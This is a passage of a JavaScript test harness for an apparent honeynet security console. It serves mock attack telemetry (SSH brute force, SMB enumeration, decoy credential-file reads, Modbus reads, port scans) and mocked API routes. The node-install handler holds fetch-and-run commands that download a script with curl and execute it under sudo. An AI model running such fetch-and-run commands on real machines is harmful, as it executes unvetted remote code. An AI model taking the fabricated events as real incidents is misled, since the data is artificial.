    payload: { protocol: 'SMBv2/v3', command: 'NEGOTIATE_PROTOCOL \\\\10.20.4.200\\IPC$' },
  },
  {
    event_id: 'evt-interact-06',
    ts: isoAgo(9 * 60_000),
    event_type: 'web.ai_chat',
    src_ip: '198.51.100.88',
    src_port: 44910,
    dst_ip: '10.20.4.12',
    dst_port: 18443,
    node_id: 'node-dmz-01',
    node_name: 'DMZ-Edge-01',
    pot_id: 'pot-web-dmz',
    service: 'https',
    service_name: 'Web 门户 (HTTPS)',
    geo: '德国 法兰克福',
    ingress_mode: 'waf_traction',
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    sensitive_visible: true,
    evidence_redacted: false,
    threat_intelligence: { matched: true, level: 3, tags: ['中危', '自动化访问'] },
    provenance: {
      ingress_mode: 'waf_traction',
      domain_id: PROD_DOMAIN_ID,
      verified_by: 'hmac',
      waf_id: 'Core-雷池 SafeLine',
      traction_rule_id: 'rule-ssrf-probe',
      original_host: 'finance.example.invalid',
      original_uri: '/status/chat',
    },
    detections: [
      { rule_key: 'rule-ai-chat-probe', name: '诱导业务对话接口探测', severity: 'medium', source: 'builtin', confirmed: true, stage: 'server' },
    ],
    payload: {
      interaction_id: INTERACTION_ID,
      step: 6,
      turn: 5,
      stage: 'chat',
      intent: 'details',
      source: 'model',
      reason: 'ok',
    },
  },
  {
    event_id: 'evt-darkip-ssh-04',
    ts: isoAgo(13 * 60_000),
    event_type: 'ssh.credential',
    src_ip: '198.51.100.42',
    src_port: 55214,
    dst_ip: '192.0.2.200',
    dst_port: 2222,
    node_id: 'node-dmz-01',
    node_name: 'DMZ-Edge-01',
    pot_id: 'pot-ssh-prod',
    service: 'ssh',
    service_name: 'SSH 远程终端',
    geo: '中国 香港',
    ingress_mode: 'darkip_migration',
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    threat_intelligence: { matched: true, level: 4, tags: ['高危', '暴力破解'] },
    provenance: {
      ingress_mode: 'darkip_migration',
      domain_id: DMZ_DOMAIN_ID,
      darkip_mode: 'l3_sinkhole_route',
      migrated_ip: '192.0.2.200',
    },
    detections: [
      { rule_key: 'rule-ssh-brute', name: 'SSH 弱口令凭据爆破', severity: 'high', source: 'builtin', confirmed: true, stage: 'server' },
    ],
    payload: { username: 'ops_deploy', password: '[MASKED]', mechanism: 'password' },
  },
  {
    event_id: 'evt-decoy-file-05',
    ts: isoAgo(18 * 60_000),
    event_type: 'decoy.file',
    src_ip: '10.20.0.88',
    src_port: 0,
    dst_ip: '10.20.0.21',
    dst_port: 0,
    node_id: 'node-mac-02',
    node_name: 'Mac-Gateway-02',
    decoy_id: 'dec-1',
    service: 'decoy',
    service_name: '蜜饵服务',
    geo: '内网 · VLAN 120',
    ingress_mode: 'direct',
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    detections: [
      { rule_key: 'rule-decoy-read', name: '高价值凭据蜜饵读取命中', severity: 'critical', source: 'builtin', confirmed: true, stage: 'server' },
    ],
    payload: { filename: '/Users/shared/.db-backup.env', command: 'READ_FILE' },
  },
  {
    event_id: 'evt-modbus-06',
    ts: isoAgo(24 * 60_000),
    event_type: 'modbus.operation',
    src_ip: '10.20.0.199',
    src_port: 47021,
    dst_ip: '10.20.0.41',
    dst_port: 502,
    node_id: 'node-ot-04',
    node_name: 'OT-Sensor-04',
    pot_id: 'pot-modbus-ot',
    service: 'modbus',
    service_name: 'Modbus TCP 网关',
    geo: '工控区 · VLAN 30',
    ingress_mode: 'direct',
    network_domain_id: OT_DOMAIN_ID,
    network_domain_name: '工控隔离区 OT',
    detections: [
      { rule_key: 'rule-modbus-coil', name: 'Modbus 寄存器越权读取', severity: 'high', source: 'builtin', confirmed: true, stage: 'server' },
    ],
    payload: { command: 'FC03 Read Holding Registers (addr=40001, count=16)' },
  },
];

const interactionSteps = [
  { event_id: 'evt-interact-01', ts: isoAgo(12 * 60_000), step: 1, turn: 1, stage: 'overview', intent: 'overview', source: 'local', reason: 'fixed', alert_count: 0 },
  { event_id: 'evt-interact-02', ts: isoAgo(11 * 60_000), step: 2, turn: 2, stage: 'details', intent: 'details', source: 'model', reason: 'ok', alert_count: 0 },
  { event_id: 'evt-interact-03', ts: isoAgo(10.5 * 60_000), step: 3, turn: 3, stage: 'chat', intent: 'status', source: 'model', reason: 'ok', alert_count: 1 },
  { event_id: 'evt-interact-04', ts: isoAgo(10 * 60_000), step: 4, action: 'observe', pattern: 'discovery_then_protocol', hits: 3, signals: ['agent_discovery', 'tool_protocol'], alert_count: 0 },
  { event_id: 'evt-interact-05', ts: isoAgo(9.5 * 60_000), step: 5, turn: 4, stage: 'chat', intent: 'total', source: 'fallback', reason: 'busy', alert_count: 0 },
  { event_id: 'evt-interact-06', ts: isoAgo(9 * 60_000), step: 6, turn: 5, stage: 'chat', intent: 'details', source: 'model', reason: 'ok', alert_count: 1 },
];

const alerts = [
  {
    id: 'alt-01',
    event_id: 'evt-waf-sqli-01',
    title: 'WAF 牵引捕获高危 SQL 注入联合查询探测',
    description: 'DMZ-OpenResty 经 HMAC 签名校验牵引至财务门户 HTTPS，已触发 SOAR 自动编排',
    level: 'critical',
    source_ip: '203.0.113.55',
    service: 'https',
    created_at: isoAgo(4 * 60_000),
    status: 'new',
  },
  {
    id: 'alt-02',
    event_id: 'evt-darkip-smb-02',
    title: '空闲 IP 迁移捕获内网 SMB 横向枚举请求',
    description: 'Core-S12700 L3 黑洞路由牵引 10.20.4.200:445 命中未授权共享访问',
    level: 'critical',
    source_ip: '10.20.4.91',
    service: 'smb',
    created_at: isoAgo(7 * 60_000),
    status: 'new',
  },
  {
    id: 'alt-03',
    event_id: 'evt-decoy-file-05',
    title: '文件蜜饵被读取：财务备份数据库凭据',
    description: 'Mac-GW-02 上托管文件 /Users/shared/.db-backup.env 发生读取事件',
    level: 'high',
    source_ip: '10.20.0.88',
    service: 'decoy',
    created_at: isoAgo(18 * 60_000),
    status: 'new',
  },
  {
    id: 'alt-04',
    event_id: 'evt-modbus-06',
    title: '工控隔离区 OT Modbus 寄存器越权读取',
    description: 'OT-Sensor-04 捕获未授权主机读取 PLC Holding Registers',
    level: 'high',
    source_ip: '10.20.0.199',
    service: 'modbus',
    created_at: isoAgo(24 * 60_000),
    status: 'new',
  },
  {
    id: 'alt-05',
    event_id: 'evt-darkip-ssh-04',
    title: '空闲 IP 迁移捕获 SSH 弱口令凭据爆破',
    description: 'DMZ-Edge-01 承接 192.0.2.200:2222 连续登录尝试',
    level: 'medium',
    source_ip: '198.51.100.42',
    service: 'ssh',
    created_at: isoAgo(75 * 60_000),
    status: 'acked',
  },
];

const scanEvents = [
  {
    event_id: 'scan-01',
    ts: isoAgo(6 * 60_000),
    event_type: 'port.scan',
    src_ip: '203.0.113.104',
    geo: '中国 香港',
    node_id: 'node-dmz-01',
    node_name: 'DMZ-Edge-01',
    node_address: '198.51.100.12',
    dst_ip: '192.0.2.12',
    payload: { protocol: 'tcp', attempts: 184, distinct_ports: 14, ports: [21, 22, 23, 80, 443, 445, 1433, 3306, 3389, 5432, 6379, 8080] },
  },
  {
    event_id: 'scan-02',
    ts: isoAgo(11 * 60_000),
    event_type: 'port.scan',
    src_ip: '10.20.4.91',
    geo: '内网 · VLAN 120',
    node_id: 'node-dmz-01',
    node_name: 'DMZ-Edge-01',
    node_address: '10.20.4.12',
    dst_ip: '10.20.4.200',
    payload: { protocol: 'tcp', attempts: 92, distinct_ports: 8, ports: [22, 135, 139, 445, 1433, 3306, 3389, 5985] },
  },
  {
    event_id: 'scan-03',
    ts: isoAgo(19 * 60_000),
    event_type: 'port.scan',
    src_ip: '198.51.100.77',
    geo: '日本 东京',
    node_id: 'node-dmz-01',
    node_name: 'DMZ-Edge-01',
    node_address: '198.51.100.12',
    dst_ip: '192.0.2.200',
    payload: { protocol: 'udp', attempts: 64, distinct_ports: 6, ports: [53, 123, 161, 500, 1900, 5353] },
  },
  {
    event_id: 'scan-04',
    ts: isoAgo(29 * 60_000),
    event_type: 'port.scan',
    src_ip: '10.20.0.199',
    geo: '工控区 · VLAN 30',
    node_id: 'node-ot-04',
    node_name: 'OT-Sensor-04',
    node_address: '10.20.0.41',
    dst_ip: '10.20.0.41',
    payload: { protocol: 'tcp', attempts: 48, distinct_ports: 5, ports: [22, 102, 502, 1883, 47808] },
  },
  {
    event_id: 'scan-05',
    ts: isoAgo(44 * 60_000),
    event_type: 'port.scan',
    src_ip: '2001:db8::42',
    geo: '美国 弗吉尼亚',
    node_id: 'node-dmz-01',
    node_name: 'DMZ-Edge-01',
    node_address: '198.51.100.12',
    dst_ip: '192.0.2.12',
    payload: { protocol: 'tcp', attempts: 120, distinct_ports: 10, ports: [22, 80, 443, 6379, 8000, 8080, 8443, 9000, 9200, 27017] },
  },
];

const coverageScopes = [
  {
    id: 'scope-prod',
    name: '生产核心业务网段',
    cidr: '10.20.0.0/24',
    vlan: 120,
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    count: 6,
    confirmed: 3,
    revision: 4,
    addresses: ['10.20.0.21', '10.20.0.22', '10.20.0.23', '10.20.0.25', '10.20.0.41', '10.20.0.99'],
  },
  {
    id: 'scope-dmz',
    name: '互联网边界 DMZ 网段',
    cidr: '192.0.2.0/24',
    vlan: 10,
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    count: 4,
    confirmed: 3,
    revision: 2,
    addresses: ['192.0.2.12', '192.0.2.13', '192.0.2.14', '192.0.2.15'],
  },
  {
    id: 'scope-ot',
    name: '工控隔离区 PLC 网段',
    cidr: '10.20.0.0/24',
    vlan: 30,
    network_domain_id: OT_DOMAIN_ID,
    network_domain_name: '工控隔离区 OT',
    count: 3,
    confirmed: 2,
    revision: 1,
    addresses: ['10.20.0.41', '10.20.0.42', '10.20.0.43'],
  },
];

const scopeDetails = {
  'scope-prod': [
    { ip: '10.20.0.21', status: 'confirmed', node_id: 'node-mac-02', node_name: 'Mac-Gateway-02', matches: 2, observed_at: isoAgo(12_000) },
    { ip: '10.20.0.22', status: 'confirmed', node_id: 'node-mac-02', node_name: 'Mac-Gateway-02', matches: 1, observed_at: isoAgo(12_000) },
    { ip: '10.20.0.23', status: 'confirmed', node_id: 'node-win-03', node_name: 'Win-Core-03', matches: 1, observed_at: isoAgo(15_000) },
    { ip: '10.20.0.25', status: 'no_binding', reason: 'wildcard', node_id: 'node-win-03', node_name: 'Win-Core-03' },
    { ip: '10.20.0.41', status: 'unverified', reason: 'domain_mismatch', node_id: 'node-ot-04', node_name: 'OT-Sensor-04' },
    { ip: '10.20.0.99', status: 'unmanaged' },
  ],
};

const intelSources = [
  { src_ip: '203.0.113.55', geo: '新加坡', count: 312, first_seen: isoAgo(18 * 3600_000), last_seen: isoAgo(4 * 60_000), node_count: 2, service_count: 4, pot_count: 5, waf_traction_count: 248, darkip_count: 64 },
  { src_ip: '198.51.100.88', geo: '德国 法兰克福', count: 214, first_seen: isoAgo(15 * 3600_000), last_seen: isoAgo(9 * 60_000), node_count: 2, service_count: 3, pot_count: 3, waf_traction_count: 162, darkip_count: 52 },
  { src_ip: '203.0.113.104', geo: '中国 香港', count: 168, first_seen: isoAgo(12 * 3600_000), last_seen: isoAgo(6 * 60_000), node_count: 1, service_count: 4, pot_count: 4, waf_traction_count: 140, darkip_count: 0 },
  { src_ip: '10.20.4.91', geo: '内网 · VLAN 120', count: 129, first_seen: isoAgo(8 * 3600_000), last_seen: isoAgo(7 * 60_000), node_count: 2, service_count: 2, pot_count: 3, waf_traction_count: 0, darkip_count: 129 },
  { src_ip: '198.51.100.42', geo: '日本 东京', count: 94, first_seen: isoAgo(21 * 3600_000), last_seen: isoAgo(13 * 60_000), node_count: 2, service_count: 3, pot_count: 3, waf_traction_count: 31, darkip_count: 63 },
  { src_ip: '2001:db8::42', geo: '美国 弗吉尼亚', count: 76, first_seen: isoAgo(10 * 3600_000), last_seen: isoAgo(44 * 60_000), node_count: 1, service_count: 2, pot_count: 2, waf_traction_count: 44, darkip_count: 0 },
  { src_ip: '192.0.2.77', geo: '英国 伦敦', count: 52, first_seen: isoAgo(14 * 3600_000), last_seen: isoAgo(52 * 60_000), node_count: 1, service_count: 1, pot_count: 1, waf_traction_count: 52, darkip_count: 0 },
];

const server = await preview({
  configFile: false,
  root: webRoot,
  preview: { host: '127.0.0.1', port: 0, strictPort: true },
});
const base = `http://127.0.0.1:${server.httpServer.address().port}`;
const browser = await chromium.launch({
  headless: true,
  channel: process.env.CHROME_CHANNEL || 'chrome',
  args: ['--force-device-scale-factor=2', '--disable-site-isolation-trials'],
});

try {
  const context = await browser.newContext({
    viewport: { width: 1440, height: 900 },
    deviceScaleFactor: 2,
    timezoneId: 'Asia/Shanghai',
  });

  await context.addInitScript(() => {
    if (window !== window.top) return;
    localStorage.setItem('honeynet_token', 'demo-console-token');
    localStorage.setItem('honeynet_user', JSON.stringify({ id: 'admin-1', username: 'secops-admin', display_name: 'SecOps 管理员', role: 'admin' }));
    localStorage.setItem('honeynet_theme', 'light');
    window.WebSocket = class {
      constructor() {
        setTimeout(() => this.onopen?.(), 15);
      }
      close() {}
      send() {}
    };
  });
  await context.routeWebSocket('**/*', () => {});

  const errors = [];

  await context.route('**/*', async (route) => {
    const req = route.request();
    const url = new URL(req.url());
    if (url.origin !== base) {
      errors.push(`External request blocked: ${url.href}`);
      return route.abort();
    }
    if (url.pathname === '/__web_persona_portal') {
      return route.fulfill({ status: 200, contentType: 'text/html; charset=utf-8', body: webPersonaShowcasePageHTML });
    }
    const personaSiteMatch = url.pathname.match(/^\/__persona_site\/([^/]+)(\/.*)?$/);
    if (personaSiteMatch) {
      const code = decodeURIComponent(personaSiteMatch[1]);
      return serveLocalPersonaAsset(route, url, code, `/__persona_site/${personaSiteMatch[1]}`);
    }
    const previewSiteMatch = url.pathname.match(/^\/api\/v1\/pot-services\/([^/]+)\/preview-site\/([^/]+)(\/.*)?$/);
    if (previewSiteMatch) {
      const code = decodeURIComponent(previewSiteMatch[1]);
      return serveLocalPersonaAsset(route, url, code, `/api/v1/pot-services/${previewSiteMatch[1]}/preview-site/${previewSiteMatch[2]}`);
    }
    if (!url.pathname.startsWith('/api/')) {
      return route.continue();
    }

    const path = url.pathname.slice('/api/v1'.length);
    const params = Object.fromEntries(url.searchParams);
    const reply = (data, status = 200) => route.fulfill({ status, json: status < 400 ? { data } : data });

    if (path === '/platform/branding') {
      return reply({ system_name: 'Honeynet', system_version: '0.31.2' });
    }
    if (path === '/ai/status') {
      return reply({ enabled: true, configured: true, pi_enabled: true, pi_configured: true, pi_local_only: true });
    }
    if (path === '/dashboard/summary') {
      return reply({
        nodes: 4, online_nodes: 4, pots: 18, running_pots: 18, unsettled_pots: 0,
        events_24h: 1842, new_alerts: 4, urgent_alerts: 2, aging_alerts: 1,
        observed_at: new Date(NOW).toISOString(), server_healthy: true, version: '0.31.2',
      });
    }
    if (path === '/dashboard/trends') {
      const counts = [612, 845, 734, 1190, 956, 1528, 1842];
      return reply(counts.map((count, idx) => ({ day: dayKey(6 - idx), count })));
    }
    if (path === '/dashboard/insights') {
      const to = params.to || new Date(NOW).toISOString();
      return reply({
        from: new Date(Date.parse(to) - 86_400_000).toISOString(),
        to,
        total: 1842,
        services: [
          { name: 'https', count: 742 },
          { name: 'ssh', count: 428 },
          { name: 'mysql', count: 286 },
          { name: 'smb', count: 214 },
          { name: 'redis', count: 172 },
        ],
        pots: [
          { name: 'pot-web-dmz', count: 742 },
          { name: 'pot-ssh-prod', count: 428 },
          { name: 'pot-mysql-prod', count: 286 },
          { name: 'pot-smb-darkip', count: 214 },
          { name: 'pot-redis-prod', count: 172 },
        ],
        pot_names: Object.fromEntries(pots.map((p) => [p.id, p.name])),
        target_ips: [
          { name: '192.0.2.12', count: 680 },
          { name: '10.20.4.200', count: 412 },
          { name: '10.20.0.21', count: 356 },
          { name: '192.0.2.200', count: 224 },
          { name: '10.20.0.41', count: 170 },
        ],
        event_types: [
          { name: 'web.request', count: 618 },
          { name: 'ssh.credential', count: 428 },
          { name: 'smb.negotiate', count: 214 },
          { name: 'mysql.query', count: 286 },
          { name: 'web.ai_chat', count: 124 },
        ],
        risks: [
          { name: 'critical', count: 146 },
          { name: 'high', count: 488 },
          { name: 'medium', count: 512 },
          { name: 'low', count: 420 },
          { name: 'info', count: 276 },
        ],
      });
    }
    if (path === '/dashboard/top-attackers') {
      return reply(intelSources.slice(0, 7).map((s) => ({ src_ip: s.src_ip, count: s.count })));
    }
    if (path === '/dashboard/recent-events') {
      return reply({
        items: [
          ...events,
          { event_id: 'evt-sc-7', ts: isoAgo(28 * 60_000), event_type: 'mysql.query', src_ip: '203.0.113.55', src_port: 49211, node_name: 'Mac-GW-02', node_address: '10.20.0.21', dst_ip: '10.20.0.22', dst_port: 3306, service: 'mysql' },
          { event_id: 'evt-sc-8', ts: isoAgo(33 * 60_000), event_type: 'redis.command', src_ip: '198.51.100.88', src_port: 52301, node_name: 'Win-Core-03', node_address: '10.20.0.23', dst_ip: '10.20.0.23', dst_port: 6379, service: 'redis' },
          { event_id: 'evt-sc-9', ts: isoAgo(39 * 60_000), event_type: 'web.credential', src_ip: '203.0.113.104', src_port: 54120, node_name: 'DMZ-Edge-01', node_address: '198.51.100.12', dst_ip: '192.0.2.12', dst_port: 18443, service: 'https' },
          { event_id: 'evt-sc-10', ts: isoAgo(44 * 60_000), event_type: 'port.scan', src_ip: '2001:db8::42', src_port: 61002, node_name: 'DMZ-Edge-01', node_address: '198.51.100.12', dst_ip: '192.0.2.12', dst_port: 22, service: 'sense' },
        ],
      });
    }

    if (path === '/operations/posture') {
      return reply({
        items: nodes.map((n) => ({
          ...n,
          node_id: n.id,
          can_recheck: true,
          coverage: 'confirmed',
          desired: pots.filter((p) => p.node_id === n.id).length || 1,
          running: pots.filter((p) => p.node_id === n.id).length || 1,
          pending_decoys: 0,
        })),
        total: nodes.length,
        snapshot: {
          nodes: nodes.length,
          observed_at: isoAgo(8_000),
          valid_until: isoAhead(90_000),
          coverage: { confirmed: 4, no_target: 0, unverified: 0, pending_decoys: 0 },
          delivery: { unknown: 0, attention: 0, approaching: 0, queued: 420, high: 0, write_failed: 0, failures: 0, awaiting_sample: 0 },
        },
      });
    }
    if (path === '/operations/coverage-scopes') {
      return reply({
        observed_at: isoAgo(5_000),
        valid_until: isoAhead(120_000),
        total: coverageScopes.length,
        listeners: { loopback: 1, wildcard: 2, explicit: 15, unknown: 0, unverified: 0 },
        items: coverageScopes,
      });
    }
    if (path.startsWith('/operations/coverage-scopes/')) {
      const id = path.split('/').pop();
      const scope = coverageScopes.find((s) => s.id === id) || coverageScopes[0];
      const rows = scopeDetails[scope.id] || [];
      return reply({
        observed_at: isoAgo(5_000),
        valid_until: isoAhead(120_000),
        total: rows.length,
        listeners: { loopback: 1, wildcard: 2, explicit: 15, unknown: 0, unverified: 0 },
        scope,
        items: rows,
      });
    }
    if (path === '/operations/pi/snapshot') {
      return reply({
        run_id: 'shift-handover-v029',
        observed_at: isoAgo(2_000),
        expires_at: isoAhead(180_000),
        topics: ['alerts', 'coverage', 'delivery'],
        summary_source: 'snapshot',
        summary: '4 个纳管节点运行与配置回执已核实；5 条 WAF 牵引租约与 4 条空闲 IP 迁移生效中，无冲突让位。建议优先复核 2 条高危待确认告警及 生产核心 VLAN 120 覆盖缺口。',
        recommendations: [
          { topic: 'alerts', reason: '当前有 2 条紧急告警（WAF 牵引 SQLi 与空闲 IP 横向 SMB）待人工确认。', action: '复核紧急待确认告警', path: '/alerts?status=new' },
          { topic: 'coverage', reason: '生产核心业务网段存在 3 个未精确绑定 IP（含跨域与通配监听）。', action: '核对业务地址清单', path: '/dashboard?check=addresses' },
        ],
        interactions: {
          web: { configured: 2, applied: 2 },
          chat: { configured: 1, applied: 1 },
          terminal: { configured: 2, applied: 2 },
          model_config: { configured: 3, unconfigured: 1, invalid: 0, unverified: 0 },
          activity: {
            web: { model: 42, fallback: 6, unconfigured: 2, local: 38, unknown: 0 },
            chat: { model: 29, fallback: 4, unconfigured: 0, local: 15, unknown: 0 },
            terminal: { model: 51, fallback: 3, unconfigured: 1, local: 19, unknown: 0 },
            probes: { observed: 18, limited: 4, unknown: 0 },
          },
        },
        steering: {
          network_domains: 4,
          active_traction_leases: 5,
          active_darkip_leases: 4,
          conflict_yielded_leases: 0,
        },
        records: [
          { topic: 'alerts', metrics: [{ label: '待确认告警', value: 4 }, { label: '高危及紧急', value: 2, focus: 'urgent' }, { label: '已满一小时', value: 1, focus: 'aging' }] },
          { topic: 'coverage', metrics: [{ label: '纳管在线节点', value: 4 }, { label: '运行已核实 Web 蜜罐', value: 6 }, { label: '授权清单', value: 3, focus: 'addresses' }] },
          { topic: 'delivery', metrics: [{ label: '待上传事件', value: 420 }, { label: '投递失败节点', value: 0 }] },
        ],
      });
    }
    if (path === '/operations/followups') {
      return reply({ server_time: isoAgo(2_000), items: [] });
    }

    if (path === '/network-domains') {
      return reply({ items: domains, total: domains.length, page: 1, page_size: 200 });
    }
    if (path.startsWith('/network-domains/')) {
      const id = path.split('/')[2];
      return reply(domains.find((d) => d.id === id) || domains[0]);
    }

    if (path === '/nodes') {
      if (params.node_id) {
        const found = nodes.find((n) => n.id === params.node_id);
        return reply({ items: found ? [found] : [], total: found ? 1 : 0, server_time: new Date(NOW).toISOString() });
      }
      const filtered = params.network_domain_id ? nodes.filter((n) => n.primary_domain_id === params.network_domain_id) : nodes;
      return reply({ items: filtered, total: filtered.length, server_time: new Date(NOW).toISOString() });
    }
    if (path.endsWith('/install') && req.method() === 'POST') {
      const id = path.split('/')[2];
      const node = nodes.find((n) => n.id === id) || nodes[0];
      const args = `--server 'https://console.example.invalid' --agent-url 'https://relay-dmz.example.invalid:8443' --ca-sha256 '4e9a1c0b...' --node-id '${node.id}' --token 'tok_demo_ephemeral_30m' --domain 'dmz-edge-vlan10' --proxy 'http://proxy-dmz.example.invalid:3128'`;
      return reply({
        node,
        install_commands: {
          linux: `curl -fsSL https://console.example.invalid/download/install-agent.sh -o install.sh && sudo sh install.sh ${args}`,
          darwin: `curl -fsSL https://console.example.invalid/download/install-agent-darwin.sh -o install-darwin.sh && sudo sh install-darwin.sh ${args}`,
          windows: `Install-HoneynetAgent -Server 'https://console.example.invalid' -AgentURL 'https://relay-dmz.example.invalid:8443' -NodeID '${node.id}' -Token 'tok_demo_ephemeral_30m' -Domain 'dmz-edge-vlan10' -Proxy 'http://proxy-dmz.example.invalid:3128'`,
          docker: `docker run -d --name honeynet-agent --restart unless-stopped -e HONEYPOT_IMMUTABLE_RUNTIME=1 -e HTTPS_PROXY='http://proxy-dmz.example.invalid:3128' -v honeynet-agent-state:/var/lib/honeynet-agent honeynet/agent:v0.31.2 ${args} --disable-self-update`,
          local_enrollment: false,
        },
      });
    }

    if (path === '/pot-services') {
      const cats = ['安全网关', 'OA系统', 'Web 服务', '系统终端', '数据库', '文件与内网', '工控协议'];
      if (Number(params.page) > 1) {
        return reply({ items: [], total: 111, categories: cats });
      }
      return reply({ items: potServices, total: 111, categories: cats });
    }
    if (path === '/pot-services/ruoyi/preview') {
      return reply({
        code: 'ruoyi',
        name: '若依管理系统',
        category: 'OA系统',
        protocol: 'tcp',
        default_port: 9213,
        is_web: true,
        https: true,
        entry_path: 'index.html',
        index_path: 'index.html',
        preview_url: '/api/v1/pot-services/ruoyi/preview-site/1999999999.0123456789abcdef0123456789abcdef/index.html',
        asset_count: 30,
        capture_fields: ['username', 'password', 'validateCode'],
        routes: [
          { method: 'GET', path: '/', status: 200, content_type: 'text/html; charset=utf-8' },
          { method: 'POST', path: '/login', status: 200, content_type: 'application/json; charset=utf-8' },
        ],
        html_preview: ruoyiPortalHTML,
      });
    }
    if (path === '/pot-services/sangfor-vpn/preview') {
      return reply({
        code: 'sangfor-vpn',
        name: '深信服 SSL VPN',
        category: '安全网关',
        protocol: 'tcp',
        default_port: 9091,
        is_web: true,
        https: true,
        entry_path: 'index.html',
        index_path: 'index.html',
        preview_url: '/api/v1/pot-services/sangfor-vpn/preview-site/1999999999.0123456789abcdef0123456789abcdef/index.html',
        asset_count: 87,
        capture_fields: ['username', 'password'],
        routes: [
          { method: 'GET', path: '/', status: 200, content_type: 'text/html; charset=utf-8' },
          { method: 'POST', path: '/login', status: 200, content_type: 'text/html; charset=utf-8' },
        ],
        html_preview: sangforPortalHTML,
      });
    }
    if (path === '/pot-templates') {
      return reply({ items: templates, total: templates.length });
    }
    if (path === '/pots') {
      const filtered = params.node_id ? pots.filter((p) => p.node_id === params.node_id) : pots;
      return reply({ items: filtered, total: filtered.length });
    }
    if (path === '/decoys') {
      return reply({ items: decoys, total: decoys.length });
    }
    if (path === '/canary/breadcrumbs') {
      return reply({ items: canaryBreadcrumbs, total: canaryBreadcrumbs.length, page: 1, page_size: 20 });
    }
    if (path === '/canary/graph') {
      return reply({
        summary: {
          total_breadcrumbs: canaryBreadcrumbs.length,
          active_breadcrumbs: 1,
          triggered_breadcrumbs: 1,
          pivot_events: 3,
          distinct_attackers: 1,
        },
        nodes: [
          { id: 'node:node-dmz-01', kind: 'source_node', ref_id: 'node-dmz-01', label: 'DMZ-Edge-01', ip: '192.0.2.12', status: 'online' },
          { id: 'decoy:dec-1', kind: 'decoy', ref_id: 'dec-1', label: '/Users/shared/.db-backup.env', hit_count: 3, last_hit_at: isoAgo(18 * 60_000) },
          { id: 'attacker:203.0.113.55', kind: 'attacker', ref_id: '203.0.113.55', label: '203.0.113.55', ip: '203.0.113.55' },
          { id: 'pot:pot-mysql-prod', kind: 'target_pot', ref_id: 'pot-mysql-prod', label: '核心业务 MySQL (10.20.0.22:3306)', ip: '10.20.0.22', service: 'mysql' },
          { id: 'node:node-mac-02', kind: 'source_node', ref_id: 'node-mac-02', label: 'Mac-Bastion-02', ip: '10.20.0.21', status: 'online' },
          { id: 'decoy:dec-2', kind: 'decoy', ref_id: 'dec-2', label: '/root/.kube/config', hit_count: 0 },
          { id: 'pot:pot-web-dmz', kind: 'target_pot', ref_id: 'pot-web-dmz', label: '财务门户 HTTPS (192.0.2.12:18443)', ip: '192.0.2.12', service: 'https' },
        ],
        edges: [
          { id: 'edge-dep-1', kind: 'deployed_on', from: 'node:node-dmz-01', to: 'decoy:dec-1', breadcrumb_id: 'bc-db-dmz-01' },
          { id: 'edge-lure-1', kind: 'lures_to', from: 'decoy:dec-1', to: 'pot:pot-mysql-prod', breadcrumb_id: 'bc-db-dmz-01', token_kind: 'db_password' },
          {
            id: 'edge-pivot-1',
            kind: 'pivoted_to',
            from: 'attacker:203.0.113.55',
            to: 'pot:pot-mysql-prod',
            breadcrumb_id: 'bc-db-dmz-01',
            decoy_id: 'dec-1',
            source_node_id: 'node-dmz-01',
            matched_field: 'password',
            hit_count: 3,
            time_to_pivot_seconds: 50,
            sample_event_id: 'evt-canary-01',
          },
          { id: 'edge-dep-2', kind: 'deployed_on', from: 'node:node-mac-02', to: 'decoy:dec-2', breadcrumb_id: 'bc-kube-prod-02' },
          { id: 'edge-lure-2', kind: 'lures_to', from: 'decoy:dec-2', to: 'pot:pot-web-dmz', breadcrumb_id: 'bc-kube-prod-02', token_kind: 'kube_token' },
        ],
        observed_at: isoAgo(10_000),
      });
    }
    if (path === '/personas') {
      return reply({ items: personas });
    }
    if (path === '/personas/coherence') {
      return reply({
        summary: { evaluated_nodes: 4, coherent_nodes: 3, warning_nodes: 0, contradictory_nodes: 1, average_score: 88 },
        items: [
          {
            node_id: 'node-dmz-01',
            bind_ip: '192.0.2.12',
            node_name: 'DMZ-Edge-01',
            node_os: 'linux',
            network_domain_id: DMZ_DOMAIN_ID,
            detected_persona: 'mixed',
            status: 'contradictory',
            score: 52,
            findings: [{
              code: 'OS_PERSONA_CONTRADICTION',
              severity: 'high',
              message: '同一节点同时运行 iis-windows HTTPS 蜜罐与 Ubuntu OpenSSH Banner',
              pot_ids: ['pot-web-dmz'],
              remediation: '对该节点统一应用 linux-app-node 主机人格',
            }],
          },
        ],
        observed_at: isoAgo(10_000),
      });
    }
    if (path === '/asset-markers') {
      return reply({ items: assetMarkers, total: assetMarkers.length });
    }

    if (path === '/alerts') {
      const filtered = params.status ? alerts.filter((a) => a.status === params.status) : alerts;
      return reply({ items: filtered, total: filtered.length });
    }
    if (path.startsWith('/alerts/') && path.endsWith('/context')) {
      const alertID = decodeURIComponent(path.split('/')[2]);
      return reply({
        alert_id: alertID,
        status: 'new',
        acked_at: null,
        rule: { kind: 'detection', current_name: 'SQL 注入联合查询探测（WAF 牵引确认）' },
        deliveries: [
          { channel_name: 'SOAR 自动研判编排网关', channel_type: 'soar', status: 'sent', attempt: 1, delivered_at: isoAgo(3.8 * 60_000) },
          { channel_name: 'SecOps 应急响应 Webhook', channel_type: 'webhook', status: 'sent', attempt: 1, delivered_at: isoAgo(3.7 * 60_000) },
          { channel_name: '安全运营值班群', channel_type: 'feishu', status: 'sent', attempt: 1, delivered_at: isoAgo(3.6 * 60_000) },
        ],
      });
    }

    if (path === '/events') {
      if (params.event_type === 'port.scan') {
        return reply({ items: scanEvents, total: scanEvents.length, total_known: true, max_page: 100 });
      }
      return reply({ items: events, total: 1842, total_known: true, max_page: 100 });
    }
    if (path === '/events/artifacts') {
      return reply({ items: capturedArtifacts, total: capturedArtifacts.length, page: 1, page_size: 10 });
    }
    if (path.startsWith('/events/') && path.endsWith('/interaction')) {
      return reply({
        items: interactionSteps,
        truncated: false,
        alerts: { total: 2, acknowledged: 1, sent: 2, pending: 0, failed: 0 },
      });
    }
    if (path.startsWith('/events/')) {
      const eventID = decodeURIComponent(path.split('/')[2]);
      return reply(events.find((e) => e.event_id === eventID) || events[0]);
    }

